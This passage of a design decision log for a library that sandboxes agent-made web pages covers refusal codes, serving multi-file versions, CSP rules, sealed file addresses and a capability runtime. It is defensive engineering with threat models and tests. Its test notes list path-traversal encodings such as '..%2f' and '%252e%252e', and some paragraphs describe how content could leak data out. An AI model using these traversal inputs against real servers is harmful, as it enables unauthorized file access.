  `contentError` (so `errors: "agent"` hosts pass it on as they do every content error) that
  Porthole words and that names the address without its query or fragment: "It tried to navigate
  its frame to https://x.example/path?…, and was stopped: content never leaves its page.", with
  where links go when `openLink` is declared. `checkPage` reports it as an error.
- **A host may refuse every data call without handlers (#13).** `HostOptions.consent` (React's
  `consent` on the provider and the frame) takes a `Refused` in place of the function: every
  `consent`-gated call is refused with it, nothing is asked, the host's cache isn't read, and those
  capabilities need no handler at mount. Any other declared capability still needs one, and so does
  one whose gates the host stripped of `consent`. React compares the `Refused` by value (its code and
  message), so one written inline restarts nothing; a change between a `Refused` and a function makes
  the display again, since its handlers differ.
- **A refusal tells content why (#14).** A refused request's JSON-RPC error carries
  `data: { code, message }` (`RefusalReason`): `code` is one of `REFUSAL_CODES`,
  `consent_required` (no answer yet: the host's consent function failed, and the next call asks
  again), `denied` (the viewer said no, or the person asked to confirm declined), `rate_limited`,
  `not_allowed` (no consent function, an undeclared or malformed call, a `consent` given as a
  `Refused` with that code: not here) or `failed` (the handler threw); `message` is a sentence for
  the person viewing it. A host words its own by throwing `new Refused(code, message)` from a
  handler (a URI it doesn't serve) or from a consent function (kept as the display's answer, as
  `false` is), or by passing one as `consent`; otherwise Porthole's sentence for the code (naming
  the data for `readData` and `subscribeData`). Anything else a handler throws is `failed` in
  Porthole's words: the error's own message stays the host's (`CallOutcome.message`). The shell's
  `readData` and `subscribeData`'s `onError` reject with an `Error` whose `message` is that sentence
  and whose `code` is the code; the manual teaches the codes and to show the sentence. The JSON-RPC
  error's own `message` is unchanged (`Refused (denied)`). A host's `refused` event still names the
  bridge's `Refusal` (a handler's `Refused` is `failed` there, a consent's `denied`).

**Why.**
- 0.5.0's guard was silent: a host that learned of navigations from the frame reloading (Ferry's
  display tests; its agents hearing that their widget left its page) heard nothing, so an agent
  never learned its widget's link or form was dead. A blocked navigation is something the sandbox
  blocked, which `reportError` already reports ("Blocked by the sandbox: …"), so it rides the same
  capability, bound and rate, and no frame says anything to a host whose config says errors go
  nowhere (PRINCIPLE 4). The address is the content's word either way; the host gets it whole (it
  holds the viewer's data already), while the sentence that may reach the agent drops the query and
  fragment, where a widget that read the viewer's data would have put it.
- A page where live data must not run (Ferry: a transcript beside a preview that reaches the
  network, P079's residual) passed handlers that threw, only to satisfy the mount's check, and a
  consent that said no. The check exists so a manual never teaches a function nobody serves; with
  every call refused before any handler, the function is taught and answered, with a reason. A
  value rather than a flag: the policy is the consent's answer, known before any call, and the same
  `Refused` words the reason (PRINCIPLE 8: one option, no knob).
- "Refused (denied)" told a widget nothing it could show. The reasons are the five a widget draws
  differently (wait for permission, show it isn't allowed, back off, say it isn't available here,
  show an error), in the error's `data`, which JSON-RPC leaves to the implementation: no new
  method, and an App SDK view reads them from the error it already gets (PRINCIPLE 2).

**Rejected.**
- A `navigationBlocked` event for every config, without `reportError`: content would speak to a
  host that declared no channel for it.
- `consent: false` for refuse-all: indistinguishable at a glance from an absent consent (also a
  refusal, but one that keeps the handler check), and it carries no words.
- Passing a handler's error message to content: hosts' errors carry internals (a database
  address); content gets them only through a `Refused`.
- New `Refusal` members for the consent cases: the host-facing union stays as it was; the code
  content gets is a separate, smaller vocabulary.

**Residual.** Opaque frames get no navigate events (P079): the guard can't see their navigations,
so nothing is reported; a navigation the page's `frame-src` blocks replaces the frame's document,
which the host hears as `navigated` (P031), without the address. WebKit fires no navigate event for
`navigation.navigate()` to a site the page's `frame-src` blocks (P079): `navigated` there too.
Content can send `porthole/navigation-blocked` itself, with any address: it is its word, bound like
any error report.

**Tested.** `test/refusals.test.ts` (on `createHost` over a stand-in platform: each code over the
wire, the consent's `Refused` kept, a failing consent asked again, a handler's `Refused` and a plain
throw that keeps the host's words; `consent` as a `Refused` mounts without data handlers, refuses
both, never reads the cache, and still needs any other handler; `navigationBlocked` whole and the
content error without the query, a non-http address by its scheme, nothing without `reportError`,
the rate, malformed reports dropped); `test/mcp.test.ts` (the `/mcp` adapter carries both);
`test/agreement.test.ts` (the codes taught exactly where `readData` is); `leak/served/live.spec.ts`
(each served navigation case tells the host the sibling's address, and its content error omits
the secret; a viewer's no reaches the content as `denied` and the sentence; a host refusing all,
with no handlers, as `not_allowed` and its sentence; a handler's `Refused` for one URI);
`leak/react.spec.ts` (a `Refused` on the frame and on the provider: no data handlers, the content
told why, nothing started again on re-render); `leak/check.spec.ts` (a served widget that
navigates is told so, without the query). On Chromium, WebKit and Firefox.
**Revisit when** MCP or MCP Apps standardizes error data for refused requests (follow it), or a
host needs the navigation without `reportError`.

## P081 · 2026-10-18 · A version may be many files: the store's contract, addresses that pin a version, and how each file is served · Accepted

Task #124: an artifact is what an agent made, as it made it, and that is often a directory (a
build's output, a report with its images, a dashboard that reads its data). 0.6.0, additive: a
0.5 host's store, `{ html }`, is served as before.

**Decision.**
- **The store.** `ArtifactStore.get(id, version)` answers `{ html }` (one page, as in 0.5) or a
  `StoredFiles`: `files` (`path → { size, sha256, type? }`), `entry` (default `index.html`), `spa`
  (default false) and `read(path)` (a `Uint8Array` or a `ReadableStream`, whole; Porthole cuts the
  range a request asks for). The type a file was published with is the host's to keep (a file list),
  never served.
- **Paths, when a version is published** (`filePathProblem`, `checkFileSet`, a host calls them):
  relative, `/`-separated, case-sensitive; no empty, `.` or `..` segment; none of `\ % ? #`, a
  control character or a format character (`Cc`, `Cf`: a right-to-left override or a zero-width
  space would make a path read as another); Unicode NFC; no segment that starts or ends with a space; at most 512
  characters and 255 a segment; not under `__porthole/`; no two paths that differ only in case, no
  path that is both a file and a directory; the entry one of them.
- **Paths, when a file is asked for** (`requestFilePath`, `lookupFile`): the path below the
  version's base, decoded once; a segment that decodes to a separator, an escape, a control
  character or a dot segment names nothing (the URL parser has resolved the dot segments it
  sees). Looked up in the manifest only, never a filesystem: `""` is the entry (an entry in a
  directory: there); `dir/` is `dir/index.html`; `name` is `name`, else `name.html`, else `name/`
  (307) when `name/index.html` exists. What finds nothing: for a navigation, the entry when the
  version is a single-page app (`spa`), else the nearest `404.html` (status 404); else a plain 404.
- **Limits**, the config's (`limits.maxFiles`, `maxFileBytes`, `maxVersionBytes`; 1,000, 25 MiB,
  100 MiB by default): the manual states them, and `checkFileSet` and `lintFiles` hold a version
  to them. The server serves what the host stored.
- **Addresses on a tab** (P068). `entry.at` may answer a `FileAddress`, `{ instance, base, file }`:
  the version's own address (`/v/3/`) and the file the address asks for below it. The session the
  entry buys serves every path under `base`, and an address that isn't under it (`/`,
  `/style.css`: the latest) is redeemed to `base` + `file`. A base is a path ending in `/` whose
  segments are letters, digits and `. _ : ~ -`, never `.` or `..` (it goes into a CSP header as
  it is); `file` holds no dot segment, backslash, `?`, `#` or control character, and the address
  it makes must still be under `base`. `pinned: true` says `base` names that version and no
  other: only then are its files immutable (`/latest/` isn't pinned; its files revalidate). Where
  sessions' bases nest, the most specific serves. A request on a clean address with no session for
  it begins an entry only when a page opens (`Sec-Fetch-Mode: navigate`, a document's destination,
  or a client that sends no fetch metadata): a subresource gets a plain 401, `no-store`, with no
  nonce cookie. `versionedAddress(path)` reads the convention both first hosts
  use (`/v/<n>/<file>` pinned, any other path the latest's; a version is never `.` or `..`), and
  `versionBase(n)` is `/v/<n>/`. Each version is a directory of its origin, as Claude's content
  origin does it (`/_f/<version id>/`, measured on claude.ai 2026-10-18). `/_blob/`
  (`ASSET_LIBRARY_PATH`) is kept free outside every version for an asset library that lives
  across versions (task #124 phase 4, not built): `versionedAddress` names nothing there; it will
  need a CSP source and an access of its own, decided then. A file set's page answered as a plain
  instance is served as a frame's is (P083).
- **Answers.** Each file is typed by Porthole's table by its extension (`fileTypeOf`); one it
  doesn't know is `application/octet-stream` with `content-disposition: attachment`; every answer
  is `nosniff`. Every answer carries its CSP: a page and a script (a worker's policy is its
  script's) the page's (P082), any other file `default-src 'none'; sandbox` (an SVG or XML file
  opened on its own runs nothing). A page is `private, no-cache` with an ETag of the bytes served
  (so the host's check runs on every navigation, P050); any other file `private,
  max-age=31536000, immutable` with its `sha256` as a strong ETag; `If-None-Match` gets a 304; one
  `bytes=` range a 206 (a range past the end a 416; several ranges the whole file). Files (not
  pages) are `Cross-Origin-Resource-Policy: same-origin`. A service worker's script request
  (`Service-Worker`, `Sec-Fetch-Dest: serviceworker`) is refused.
- **Every page of a set is in the shell**, fetched or opened: its hardening, its host functions,
  its theme (P029: parsed inert, its scripts replayed, a module's relative `src` resolving from
  the page's address). Each page still writes its own skeleton (`<!doctype html>`, its head), as
  on Claude, where only the main page is wrapped in a skeleton at publish time: a skeleton is
  markup, Porthole's shell is the frame's hardening, which a page can't go without.
- **The agent's side.** `lintFiles(config, files)` lints each page as `lintContent` does, holds the
  set to the path rules and limits, and looks every relative reference up in the set (markup,
  CSS `url()` and `@import`, module imports, `new URL(…, import.meta.url)`, workers, fetches);
  `admitFiles` refuses what certainly fails (a path or limit the server won't take, no entry, a
  page `admitContent` would refuse, a page's reference that starts with `/`) and warns on the
  rest. Its scans run in linear time whatever the text (each pattern bounded and stopped at its
  own delimiters, a page's markup read tag by tag, line numbers by a search, at most 2,000
  references of a kind and 2 MiB of a file looked at), and a set over a limit, or a page over its
  own, is said so and not read further. `checkPage({ files })` serves the whole set from the
  check's own server and runs its entry; files are named by their path in its report. The manual's widget topic gets a Files
  section where a config serves them (`servesFiles`: an artifact with domain isolation).

**Why.**
- Packing a directory into one page costs a third more bytes in base64, the agent's tokens to
  write it, and a whole re-upload for one changed line. Every static host serves a set of files
  (Netlify, Cloudflare, Vercel, Firebase, GitHub Pages), and so does Claude's own content origin
  ("fetch() of files published alongside the page works with relative URLs").
- The serving rules are theirs (task124-industry-practice.md, items 7–11): Cloudflare's slash
  policy and 404 rules, a server-side type table with `nosniff` (MDN, Go's `ServeContent`), pinned
  addresses immutable, an ETag on the hash (web.dev's HTTP cache guide).
- A page loaded as the latest must not load a newer version's file published while it loads (the
  chunk-load errors SPAs hit after a deploy; Vercel's Skew Protection exists for them). The
  address that pins it must be the page's own, not the browser's: a cookie is shared by every tab
  and replaced when the next version is entered, so the redeem goes to the version's own address
  before the page loads anything.
- Every page in the shell: a page opened without it would run without its in-frame defenses (a
  nested frame's fresh realm, WebRTC where `webrtc 'block'` isn't honored), and without its host.
- `same-origin` resource policy: without the public suffix list (P047, P066) sibling content
  origins are one site, so on a tab another artifact's page could embed this one's script with the
  viewer's `Lax` cookie; nothing but the version's own pages needs to load its files (the app
  frames the page, never a file).

**Rejected.**
- A `<base>` the shell sets on the latest address (`/`, base `/v/3/`): every `#anchor` link then
  resolves to `/v/3/#anchor`, another document, and `base-uri 'none'` would have to open.
- Serving the latest's files at the latest address by the session (`/style.css` from the version the
  cookie entered): two tabs, or a newer version entered while a page loads, mix versions.
- `Cross-Origin-Resource-Policy: cross-origin` for media (task #124's plan): it would let any page
  embed a version's media, siblings with the viewer's cookie; nothing needs it.
- Only the entry in the shell, the other pages as they are (Claude's way): a page the frame opens
  would run without the frame guard (a nested frame's fresh realm, P006), WebRTC's removal (where
  `webrtc 'block'` isn't honored), the navigate guard (P079), `document.write`'s and declarative
  shadow roots' closing (P029) and the clipboard walls (P051), none of which a CSP gives; and
  without its host functions and theme. Raw HTML to a fetch (`Sec-Fetch-Dest: empty`): a page
  served without its shell could be replayed as a document (a prefetch cache, a worker's answer).
  HTML in a set is a page; data that is HTML goes as another type.
- `max-age=0` for the latest's files: the latest's address never serves a file, it goes to the
  version's own.
- The uploader's type, or sniffing (a `.txt` holding HTML would run).
- Ranges read by the host (`read(path, range)`): one whole-body contract first.
- Service workers: one answers its origin's requests with documents it makes, outside the shell
  and the CSP, and outlives the page.

**Measured** (Playwright 1.63: Chromium, WebKit, Firefox; `leak/served/files.spec.ts`): a page of
many files loads its stylesheet, a classic script, a module and its import, an image, a fetch and
a worker (whose own fetch resolves from it) by relative path, framed and on a tab; the committed
Vite + React build (`leak/fixtures/vite-react/out`, 143 KB: React 18.3.1, Vite 8.3.4, `base:
"./"`) runs as built, its lazy chunk included; a page keeps its own version's data and lazy module
when a newer version is published while it runs (framed, and on a tab opened at the latest's
address); every spelling of a way out (`..%2f`, `%252e%252e`, `%5c`, `%2f`, a backslash, `%2e%2e`
past the base) is a 404 or blocked; an `.html` published as `.txt` is `text/plain`, `nosniff`, and
runs nothing opened on its own; another artifact's page loads none of the files (its CSP stops
them before any request) and a page elsewhere can't read or run them (no CORS; CORP); no service
worker registers. Negative controls (P032): `service-worker` (the harness passes a worker's script
request on as a script's) → a service worker registers on a tab on all three engines;
`file-corp` (no resource policy) → a page elsewhere runs the set's script on all three.

**Security review (2026-10-18, of the first cut).** No critical or high finding; the changes above
for: format characters in paths, quadratic lint patterns (72 KB of `import a ` took 3.9 s; a
megabyte of any adversarial text now takes under 30 ms), a subresource that began an entry (a 302
and a nonce cookie for each), and bases (any base was immutable; `; , '` and dot segments passed).
The sealed address in reports and its lifetime: P083; a set's pages' notice: P084; versions on a
tab: P082.

**Tested.** `test/files.test.ts` (the path rules, `checkFileSet`, decoding, lookup; the type table;
the CSP; framed: the ticket's answer, headers per type, ETag and 304, ranges from bytes and
streams, 404s and `404.html`, traversal, service workers, a version's access serves that version,
an access is its origin's and ends, the host's check per file, `spa`, a 0.5 page unchanged; on a
tab: the latest goes to the version's own, a newer version doesn't reach a page, `versionedAddress`;
`lintFiles` and `admitFiles`, the Vite build lints clean; after the review: format characters; the
traversal inputs against a decoder that decodes twice (the control: they then reach above the
version) and a store that would answer any path (read is asked for manifest paths only); a
megabyte of adversarial text linted in under 200 ms, nothing read past a limit; a subresource on a
tab refused with no state; immutable only where pinned, the most specific base; bases and files
that say something else refused); `test/workers.test.ts` (on workerd:
the entry, a streamed file, a range); `test/agreement.test.ts` (the Files section exactly where
files are served, with the config's limits); `leak/served/files.spec.ts`; `leak/check.spec.ts`
(a set checked whole; a missing script told by its path).
**Revisit when** a host stores large media where ranged reads pay (R2: `read(path, range)`),
content needs offline (a service worker of Porthole's own making), the conformance runner
(`defineHostConformance`) is pointed at an app with file sets (add these cases to it), or the
content domain joins the public suffix list (then siblings are other sites, and CORP is defense in
depth only).

## P082 · 2026-10-18 · A served page with files loads its own version's files, by their path; never `'self'` · Accepted; amended by P089

**Decision.** Amends P022 for served pages with files. Their pages and scripts get the frame's CSP
with one source added to `script-src`, `style-src`, `font-src`, `img-src`, `media-src`,
`connect-src` and `worker-src` (`fileSetCspDirectives`, `FILE_SET_DIRECTIVES`; `'none'` dropped
where it was the only source): the version's own files' path on its origin, `<origin>/v/3/` on a
tab (the session's base), `<origin>/__porthole/f/` in a frame (the prefix every sealed path of the
scope shares, P083). Nothing else changes: `default-src`, `frame-src`, `object-src`, `base-uri` and
`form-action` stay `'none'`, the config's own CSP (`compile(config).csp`) has no such source, and
an opaque frame or a page without files keeps P022 whole: never `'self'`.
**Threat it re-opens.** Content may now make requests to its own origin, under its version's path:
- its requests' paths and queries reach the host's own content server (its logs), which already
  sees every request the frame makes; nothing reaches another origin;
- any file of the version runs as a script or a worker: they are the same author's;
- in a frame, a page could load another live sealed path of its scope, if it knew one: it knows
  only its own, and same-origin frames on one page are one trust domain already (one scope, one
  storage, each other's DOM through `parent.frames`).
Bounded: another version's path, Porthole's own paths (`/__porthole/d/`, `/__porthole/session`)
and a url-mode app's stay closed to its loads; the `file-self` control (the harness puts `'self'` where the CSP
names the version's path) makes a page on a tab load another version's data and module, and a
frame's `%2e%2e` past its base reach the server, on all three engines.
**Why.** Relative files are the point of a set, and they live on the page's own origin; the
industry's own content origins open it: claudeusercontent.com sends `default-src
https://www.claudeusercontent.com` (its own origin, observed), MCP Apps' baseline is `script-src
'self'`. Porthole opens less, its version's path: on a tab another version is another path.
P022's reason for never `'self'` (an opaque frame's `'self'` may be the embedding page's origin)
doesn't hold on an origin of the scope's own, and stays for opaque frames.
- Live widgets (P079) are shells, not artifacts: no files, unchanged. Porthole's libraries keep
  their own source, `<origin>/__porthole/lib/`, under no base. Per-scope labels (P047): the source is
  the scope's origin, so another scope's files never match.
- A CSP ignores a source's path after a redirect: Porthole's redirects under a base stay under it
  (`dir` → `dir/`), and every other answer on the origin that redirects goes to the app's origin
  (redirect entry), which no file directive allows.
**An artifact's versions are one trust domain** (decided after the review): one origin, one storage,
the same writers; a person who may see one version sees its history. The version's path in the CSP
keeps a page's loads to its own version, so versions never mix (P081); it is no wall between
versions. On a tab (no sandbox there), a page can open another version's address in a window it
then scripts (`window.open("/v/1/")`, under that version's CSP) or read the origin's storage another
version wrote; a frame can't open windows (no `allow-popups`). Hosts that need versions apart (a
version written by someone else, kept from viewers of another) give each its own scope, and so
its own origin; Porthole doesn't make popups `noopener`, which would close one path of several.
**Rejected.** `'self'` (every version, every Porthole path of the origin); the exact sealed path in
a frame's CSP (its length, up to kilobytes with a long scope or subject, in each of seven
directives); a wall between versions on one origin (an origin is the browser's unit: storage,
windows and workers cross it).
**Revisit when** content needs to load other versions' files (a diff view: through the host), or a
browser keeps path matching across redirects.

## P083 · 2026-10-18 · A page with files in a frame carries its access in its files' path, sealed · Accepted; amended by P091, P161

**Decision.** Amends P025 for served pages with files. The ticket's answer is the version's entry
page, in the shell, `no-store`, with no cookie; its plan carries the address of its files,
`/__porthole/f/<sealed>/`, and the shell puts it in the frame's history (`history.replaceState`)
before anything loads, so the page's relative addresses resolve there and the spent ticket leaves
the address. `<sealed>` is the session (the instance, the viewer, the end, the host's subject)
sealed with AES-256-GCM (Web Crypto) under a key derived from the server's secret
(`porthole/files`), bound to that use; it opens only on the instance's own origin, and the host's
check runs on every file (P050). A reload loads the files' address itself.
- **Its life is its own** (after the review): an address opens the page's files on its own for an
  hour at most (its `x`), never past the session's end (its `e`, `sessionSeconds`, up to 30 days).
  The shell renews it five minutes before then (`<address>__porthole/renew`, which answers only
  the page itself: same-origin, not a navigation) and moves the page to the new address in place
  (`history.replaceState`). Past `x` and before `e`, only the running page's own loads
  (`Sec-Fetch-Site: same-origin`, not a navigation) open: its modules keep the address they loaded
  from (`import.meta.url`), and their later imports must still load. An address opened on its own
  (a tab, a history entry, Firefox's "Open Frame in New Tab") ends within the hour.
- **Nothing Porthole reports names it** (after the review): the shell says the page's files'
  address as `./` in every error report, blocked navigation and notice (a stack trace, "Couldn't
  load", a link to a file that isn't a page), and the host's bridge replaces any sealed address
  content sends itself (`withoutSealedAddresses`), so neither `contentError` (which a host may give
  the agent) nor `navigationBlocked` carries it.
**Threat it re-opens.** P025 rejected "a token in the document's path (a credential in every URL
the content can read and log)". The sealed path is such a credential: whoever has it loads that
version's files as that viewer until it ends. Bounded:
- it opens one version's files on one origin: not its document path, not `/__porthole/session`,
  not a url-mode app, not another version;
- it is made in the browser's own request, never in the app's API answers or logs (as the
  ticket's URL is), and every answer sends `Referrer-Policy: no-referrer`;
- content that would leak it could send the files' bytes by the same ways; and another page can't
  embed them with it (`Cross-Origin-Resource-Policy: same-origin`, P081);
- the host's check still decides each request, and a revocation ends it (`test/files.test.ts`).
**Why.** WebKit keeps no cookie in a cross-site frame (P025, measured): a page whose files needed
the cookie would show its entry there and nothing it loads. In the path, every engine loads them.
Sealed, not signed: content reads its own address, and a grant's viewer and subject are the host's
(never shown to content). In the ticket's own answer rather than behind a redirect: P025's own
reason (the document comes with its ticket's answer), one round trip fewer, and Playwright's WebKit
can't fulfill a routed redirect ("Cannot fulfill with redirect status: 303", measured with
`checkPage`'s driver).
**Rejected.** The cookie for files (WebKit); a service worker that adds the access (P025's reasons;
and P081 refuses them); a signed token (the viewer and subject readable); a store of sessions (the
ticket store takes once, and a new store is a new table for every D1 host); a ticket per file; an
hour with no grace for the page's own loads (a single-page app's lazy chunk an hour on would fail).
**Residual.** `Sec-Fetch-Site` is a browser's word: someone outside a browser who holds an address
(from a log) can claim it, and so load that version's files until the session ends, as before the
review; revocation is the host's check (`authorize`).
**Cost.** A frame's file addresses are new each session (each seal has a fresh IV), so the browser's
cache serves a version's files within a session (its reloads and pages), not across sessions.
**Tested** (after the review): `test/files.test.ts` (the address opens on its own for an hour, then
only same-origin non-navigation loads until the session's end; renewal only from the page; the
host's check and the session's end still hold; sealed addresses taken out of what the host is
told); `leak/served/files.spec.ts` (no error report, content error or blocked navigation of a page
that throws from a module, fails to load a script, rejects with its own address and is stopped from
opening a file names `/__porthole/f/`: each says `./`; the shell renews its address under a clock
moved 56 minutes on, and the page goes on loading its files), on Chromium, WebKit and Firefox.
**Revisit when** WebKit keeps partitioned cookies in frames (then the cookie, stable addresses and
the shared cache), or hosts need a version's files cached across sessions (a seal per day). *(Amended
2026-12-03 by P161: `seal()` now derives a deterministic synthetic IV via an independent `files-iv`
subkey over the canonical payload, and `sealFiles()` quantizes `>= 24 h` sessions onto a 24-hour UTC
bucket + 1-hour grace so re-opens within the day share one address and hit the browser's private
HTTP cache; short `< 24 h` sessions remain strictly capped at their grant length, same-bucket
renewals do not rotate the address, and `authorize` + `no-store` HTML entries remain unchanged.)*

## P084 · 2026-10-18 · A served page with files opens its set's other pages in its frame · Accepted; amended by P098, P142

**Decision.** Amends P079 (no navigation to another document) and P031 (a navigated frame is
started again) for served pages with files. The shell's plan names the version's files' address
(`files.base`); its navigate guard lets a navigation go on when its destination is under it and
names a page (no extension, `.html`, `.htm`, or a directory), and tells the host first: Porthole's
own `porthole/navigating` (`NAVIGATING_METHOD`), which the shell adapter turns into its session's
`navigating` event. The host takes the frame's next load as that page: no restart, no `navigated`;
the new page's shell says hello again on the same transport. The host takes the notice only from
a display whose pages may come with files (`servesFiles`: an artifact with domain isolation), for
the next load only, within ten seconds (after the review: any display's content could send it,
and the flag lasted, so a load much later skipped P031's restart). A link to such a page opens it in
the frame, whatever its target; a link to another file of the set doesn't open, and is reported as
a blocked navigation (P080). Every other navigation is stopped, as before.
**Threat it re-opens.** A frame that navigates itself carries data out in its URL (P079's reason).
Now it may, to its own version's pages, on its own origin: the host's own content server sees the
address, as it sees a fetch there (P082). Not to another origin, not to another path of its origin,
not to a file that isn't a page (which wouldn't come in the shell). The announcement is the
content's word: it only spares a restart, which P031 says is not a wall.
**Why.** A set's other pages (Claude's contract names "further HTML pages") are links between
pages; a guard that stops them, or a host that starts the display again at its entry on each,
breaks every multi-page artifact.
**Measured.** Under `navigate-guard` (P079's control), the cases "a link to another page opens it
in the frame" (no announcement, so the display starts again) and "a page opens nothing else" (a
file that isn't a page, `/`, `/__porthole/d/…` reach the server) fail on Chromium, WebKit and
Firefox.
**Rejected.** The host opening the page (`openLink`, or a restart at the new address): the frame's
history goes, and the sealed address would land in a tab. A new bridge for each page: the host's
gates, rates and consent are the display's, across its pages.
**Residual.** The host gives annotations (P053) to the display's first page only; live
subscriptions a page left keep running until the display ends.
**Tested** (after the review): `test/files.test.ts` (the notice spares a restart for a served
artifact's display, not one sent eleven seconds before the load, and never for a widget's).
**Revisit when** hosts annotate multi-page artifacts (give the marks to each page), or an engine
Porthole supports lacks the Navigation API (then `frame-src` is the wall, and a set's pages restart
the display; since P142 they don't: the arriving page's word is sent without the API).

## P085 · 2026-10-18 · The capability runtime: one global, `porthole.use(name)`, under a contract pinned per artifact · Accepted; amended by P091, P139

Task #124 (contract §7): a page published as an artifact is an app, and an app needs more of its host
than 0.6's host functions: who is viewing, its comments, a new version of itself, an asset library,
shared data. 笑笑's measured study of Claude's artifacts (Notion, 2026-10-18) gives the shape: a page
declares `capabilities: { name: config }` at publish, calls `await claude.use(name)` and gets a
frozen namespace or null, hears permission problems when it calls, and is pinned to the runtime
contract it was written against; each capability's API is a versioned `.d.ts`. 0.7.0.

**Decision.**
- **The switch is the config's** (`PortholeConfig.runtime: "1"`, `presets.*({ runtime })`): inline
  widgets and artifact pages only (the shell's protocol). Without it a frame, its globals and its
  manual are 0.6's, byte for byte (`test/agreement.test.ts`, the existing leak suites).
- **One global.** The shell defines `porthole`, frozen and fixed, whose only member is `use(name)`
  (`shell/use.ts`, spliced into the runtime as `__RUNTIME__`). `use` never rejects: it resolves the
  capability's namespace (frozen, the same object each time) or null, and null says nothing of why
  (the host doesn't offer it here, the page didn't declare it, no host answered: a preview, a tab).
  On a tab (`window.parent === window`) it is null at once; in a frame whose host never answers,
  after the handshake gives up (10 s).
- **What is offered** comes in the handshake, in MCP Apps' own extension point:
  `hostCapabilities.experimental["porthole/runtime"] = { version, capabilities: { name: [methods] } }`,
  the display's roster (`rosterOf(config, declared)`: the built-ins the config serves, and what the
  page declared). The same for every viewer: levels refuse at call time (P087).
- **Calls** go as `porthole/call { capability, method, args }` (own-prefixed, P002), answered
  `{ value }` or a JSON-RPC error whose `data` is `{ code, message }` (P080); a watch adds a
  frame-chosen `watch` id, its updates come as `porthole/event { watch, data }`, and
  `porthole/unwatch { watch }` (a notification, never gated) ends it; at most 50 a frame.
  `data.read` and `data.subscribe` ride MCP's own `resources/*` (the cache and subscriptions of
  P079). The shell's namespace is sugar: the host's bridge decides every call, whichever way it came.
- **The contract** (`RUNTIME_CAPABILITIES`, version `"1"`): each capability a namespace of methods,
  each method served by one of the config's host functions, with a level (P087) and, for a watch,
  callbacks. The config still declares host functions and their gates (PRINCIPLE 4); the runtime
  only says how a page reaches them:

  | `use(…)` | methods | host function | built in (P086) |
  | --- | --- | --- | --- |
  | `clipboard` | `copy(text)` | `copyText` | yes |
  | `links` | `open(url)` | `openLink` | yes |
  | `downloads` | `save({ name, text \| data })` | `downloadFile` (`ui/download-file`) | yes |
  | `comments` | `open(anchor)` | `comments` (new, P090) | yes |
  | `user` | `get()` | `user` (new, answered from the viewer, P087) | no |
  | `chat` | `send(text)` | `sendPrompt` | no |
  | `data` | `read(uri)`, `subscribe(uri, onData, onError)`, `call(name, args)` | `readData`, `subscribeData`, `callTool` | no |
  | `context` | `set({ content, structuredContent })` | `setModelContext` | no |
  | `artifact` | `get()`, `publish(change)` | `artifact` (new, P088) | no |
  | `assets` | `list()`, `upload(file)`, `delete(id)` | `assets` (new, P089) | no |
  | `db` | `get`, `query`, `onSnapshot`, `set`, `update`, `delete`, `batch` | `db` (new, P088) | no |

  `resize`, `reportError` and `annotate` stay the shell's own: content never calls them by name.
- **Types.** Each capability's API is a `.d.ts` per contract version (`types/runtime/v1/`, shipped
  in the package, compiled by `pnpm typecheck` with a page-shaped `check.ts`), the call contract in
  `porthole.d.ts`. `scripts/runtime-types.ts` embeds them in `src/runtime/types.generated.ts` (a
  module, P075); the manual's new `capabilities` topic teaches the call contract, declaring, levels,
  where state goes (localStorage for one person's view, `artifact` when the page is the record, `db`
  for shared data), and each offered capability's types (`test/agreement.test.ts`: exactly the
  offered ones, as the files hold them).
- **The pin.** A declaration carries the contract version it was written against (P086); a mount
  checks the version is one this Porthole serves (`RUNTIME_VERSIONS`). A new version will be a new
  directory of types and a new table; a page keeps its own.
- **The legacy path** (`shell/legacy.ts`, since 0.7.0): 0.6's globals (`sendPrompt`, `copyText`,
  `openLink`, `readData`, `subscribeData`) are still defined for what the config declares, under a
  runtime too, so stored 0.5 and 0.6 pages run unchanged; under a runtime the manual no longer
  teaches them (`ShellPlan.legacyGlobals`, defined and untaught, asserted by the agreement test),
  and a page that declared capabilities is held to its declaration on that path as well (P086).
  Remove it when no host serves a page written before 0.7.

**Why.**
- One entry point keeps the global namespace the content's own, and a namespace per capability
  lets the manual teach a capability as one block (its declaration, its methods, its types).
- Null rather than an error at `use`: a page draws without what isn't there, wherever it is shown
  (Claude's `ArtifactCheck` preview has no runtime and resolves null too); permission is a property
  of each call (consent, rate, level), not of the page.
- The roster in the handshake: said once, in the field MCP Apps keeps for extensions, without a
  round trip per `use`.
- Pinned contracts: Claude's runtime does the same (`contract` per artifact); old pages keep the
  API they were written against.

**Rejected.**
- A global per capability (`window.db`): the content's namespace, and a new global per release.
- The name `claude`: a vendor's. `porthole` is Porthole's, the same in every host that runs it.
- A `porthole/use` request per call to `use`: a round trip for what the handshake can say once.
- Refusing at `use` (a page that branches on who views it at load) and rejecting `use`.
- Dropping 0.6's globals: every stored page that calls them would break.
- Throwing for a capability the config doesn't offer: a page is written once for many hosts.

**Revisit when** MCP Apps specifies capability negotiation for views (follow it), a second contract
version ships (its own types and table; the pins tell which pages need it), or no host serves a
page from before 0.7 (remove `shell/legacy.ts`).

## P086 · 2026-10-18 · A page declares the capabilities it uses; built-ins need no declaring; the bridge holds every path to it · Accepted; amended by P091, P094

**Decision.**
- **The declaration** is `{ capabilities: { name: config }, runtime }` (`PageDeclaration`), stored by
  the host with the artifact and given to each mount (`MountOptions.declaration`, React's
  `declaration`), checked against the config there (`checkDeclaration`: a `TypeError` for one that
  doesn't fit). Configs of their own: `data: { resources?, tools? }` (exact names, or a prefix
  ending in `*`; absent: all the host serves), `db: { rules? }` (P088), and any capability's
  `levels` (P087, raise only).
- **At publish** (`declareCapabilities({ stored, given, config, runtime? })`, the helper hosts call):
  `given` omitted carries the stored declaration forward with its pin (none stored: an empty one,
  pinned to the current contract); `{}` clears it; a non-empty object replaces it whole (anything
  not restated is revoked); each name checked against the host's offer (`declarationProblems`:
  known, offered by the config, not built in, of its own shape). The pin moves only when the author
  asks (`runtime`).
- **Built-ins** are reachable by any page whose host offers them, declared or not: `clipboard`,
  `links`, `downloads`, `comments`, whose every effect is the host's own UI, shown to the person (a
  copy it shows, a link and a download it confirms, a composer the person writes in). Everything
  else (`user`, `chat`, `data`, `context`, `artifact`, `assets`, `db`) only a page that declared it.
- **The bridge holds a call to it**, whichever way it came (`porthole/call`, or 0.6's requests and
  globals: `resources/read`, `ui/message`, …), before its arguments are read: a capability the page
  didn't declare is refused `undeclared` (content: `not_allowed`), as is a resource or tool its
  `data` doesn't name. A display with no declaration is a 0.6 page: built-ins through `use`, 0.6's
  globals and requests as before, and none of the runtime's own host functions.
- **A page can't change its own declaration**: `artifact.publish` carries none, so a new version
  made from the page keeps what its author declared.

